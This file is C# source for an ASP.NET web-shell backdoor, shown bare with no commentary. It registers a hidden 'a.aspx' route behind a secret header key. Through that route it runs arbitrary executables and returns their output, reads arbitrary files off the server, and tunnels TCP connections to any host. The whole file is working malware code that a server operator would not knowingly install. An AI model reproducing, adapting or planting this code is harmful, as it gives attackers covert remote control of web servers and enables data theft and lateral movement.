using System;
using System.IO;
using System.Net.Sockets;
using System.Diagnostics;
using System.Web;
using System.Web.Routing;
public class RouteHandler : IRouteHandler, IHttpHandler {
    public static void Install() {
        RouteTable.Routes.Add(new Route("a.aspx", new RouteHandler()));
    }
    public IHttpHandler GetHttpHandler(RequestContext requestContext) { return this; }
    public bool IsReusable { get { return false; } }
    public void ProcessRequest(HttpContext context) {
        if (context.Request.Headers["X-K"] != "reconstructed-key") return;
        switch (context.Request.Headers["X-Op"]) {
        case "info": context.Response.Write(Environment.MachineName); break;
        case "run":
            var proc = new Process();
            proc.StartInfo.FileName = context.Request.Headers["X-Exe"];
            proc.StartInfo.Arguments = context.Request.Headers["X-Args"];
            proc.StartInfo.UseShellExecute = false;
            proc.StartInfo.RedirectStandardOutput = true;
            proc.Start();
            context.Response.Write(proc.StandardOutput.ReadToEnd());
            break;
        case "file":
            context.Response.BinaryWrite(File.ReadAllBytes(context.Request.Headers["X-Dst"]));
            break;
        case "tcp":
            using (var client = new TcpClient(context.Request.Headers["X-Dst"], 443)) {
                context.Request.InputStream.CopyTo(client.GetStream());
                client.GetStream().CopyTo(context.Response.OutputStream);
            }
            break;
        }
    }
}
